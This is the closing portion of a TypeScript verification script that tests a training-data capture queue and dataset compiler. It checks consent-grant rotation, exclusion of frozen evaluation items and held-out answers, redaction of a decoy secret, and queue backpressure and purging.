      const wsGrant = join(scratch, 'ws-rotation');
      mkdirSync(wsGrant, { recursive: true });
      const oldGrant = perms.issueGrant({ workspaceDir: wsGrant, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'] });
      const rotated = { ...evA, workspaceDir: wsGrant, consentRevision: undefined };
      q2.setEnabled(wsGrant, true);
      assert.equal(q2.enqueue(rotated).accepted, true);
      perms.revokeGrant(oldGrant.grantId, 'owner_revoked');
      perms.issueGrant({ workspaceDir: wsGrant, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'] });
      assert.equal(q2.flushToDataset(wsGrant), null, 'a new grant cannot publish previously queued data');
      assert.equal(q2.enqueue(rotated).accepted, true);
      assert.equal(q2.flushToDataset(wsGrant, 'ds_rotated_capture')?.manifest.rowCounts.sft, 1);

      // 37.6.1-3: frozen eval exclusions & zero secret / held-out answer leaks in rows or rejectedPreview
      const decoySecret = 'sk-decoy3761SecretMarker99999999';
      const heldOutAns = 'SECRET_HELD_OUT_ANSWER_3761';
      const wsC = join(scratch, 'ws-3761-compile');
      mkdirSync(wsC, { recursive: true });
      const compiled = compileForgeDataset({
        workspaceDir: wsC,
        datasetId: 'ds_3761_filters',
        formats: ['sft'],
        frozenEvalRules: {
          frozenIssueIds: ['ISS-100'],
          cutoffIso: '2026-12-01T00:00:00Z',
          frozenSourceFamilies: ['eval-family'],
          heldOutAnswers: [heldOutAns],
        },
        diffPairs: [
          { sourceId: 'ok-1', prompt: `Clean task ${decoySecret}`, chosen: 'Clean fix', split: 'train' },
          { sourceId: 'bad-issue', prompt: 'Frozen issue', chosen: 'x', split: 'train', issueId: 'ISS-100' },
          { sourceId: 'bad-date', prompt: 'After cutoff', chosen: 'x', split: 'train', createdAt: '2026-12-10T00:00:00Z' },
          { sourceId: 'bad-family', prompt: 'Frozen family', chosen: 'x', split: 'train', sourceFamily: 'eval-family' },
          { sourceId: 'bad-sol', prompt: 'Solution', chosen: 'x', split: 'train', isSolution: true },
          { sourceId: 'bad-teacher', prompt: 'Teacher rewrite', chosen: 'x', split: 'train', isTeacherRewrite: true },
          { sourceId: heldOutAns, prompt: 'Contains answer', chosen: `result is ${heldOutAns}`, split: 'train' },
        ],
      });
      const trainRows = readFileSync(compiled.splitFiles.sft!.train, 'utf8');
      const manifestText = JSON.stringify(compiled.manifest);
      assert.equal(trainRows.includes(decoySecret), false, 'decoy secret must be redacted');
      assert.equal(trainRows.includes(heldOutAns), false, 'held-out answer must not reach train');
      assert.equal(manifestText.includes(heldOutAns), false, 'held-out answer must never appear in manifest/preview');
      assert.equal(manifestText.includes(decoySecret), false, 'decoy secret must never appear in manifest');
      assert.equal(compiled.manifest.filterCounts?.frozen_issue, 1);
      assert.equal(compiled.manifest.filterCounts?.after_eval_cutoff, 1);
      assert.equal(compiled.manifest.filterCounts?.frozen_source_family, 1);
      assert.equal(compiled.manifest.filterCounts?.solution_excluded, 1);
      assert.equal(compiled.manifest.filterCounts?.teacher_rewrite_excluded, 1);
      assert.equal(compiled.manifest.filterCounts?.held_out_answer_excluded, 1);
      assert.equal(compiled.manifest.filterCounts?.accepted_train_rows, 1);
      assert.ok((compiled.manifest.rejectedPreview?.length ?? 0) >= 6);

      // 37.6.1-4: queue saturation backpressure + withdraw before flush prevents later consumption
      const q3 = new ForgeBackgroundCaptureQueue({ maxQueueSize: 2, permissionStore: perms });
      q3.setEnabled(wsA, true);
      assert.equal(q3.enqueue({ ...evA, eventId: 'sat-1', chosen: 's1' }).accepted, true);
      assert.equal(q3.enqueue({ ...evA, eventId: 'sat-2', chosen: 's2' }).accepted, true);
      assert.equal(q3.enqueue({ ...evA, eventId: 'sat-3', chosen: 's3' }).reason, 'queue_full_dropped');
      assert.equal(q3.getStats(wsA).droppedCount, 1);
      assert.equal(q3.purge(wsA), 2);
      assert.equal(q3.flushToDataset(wsA), null);
      // Purged un-flushed event can be re-evaluated later only if re-authorized (not permanently stuck in dedup)
      assert.equal(q3.enqueue({ ...evA, eventId: 'sat-1', chosen: 's1' }).accepted, true);
    });
  } finally {
    rmSync(scratch, { recursive: true, force: true, maxRetries: 5 });
  }

  console.log(`\nverify-phase37-forge-core: ${passed} passed, ${failed} failed`);
  if (failed > 0) process.exit(1);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
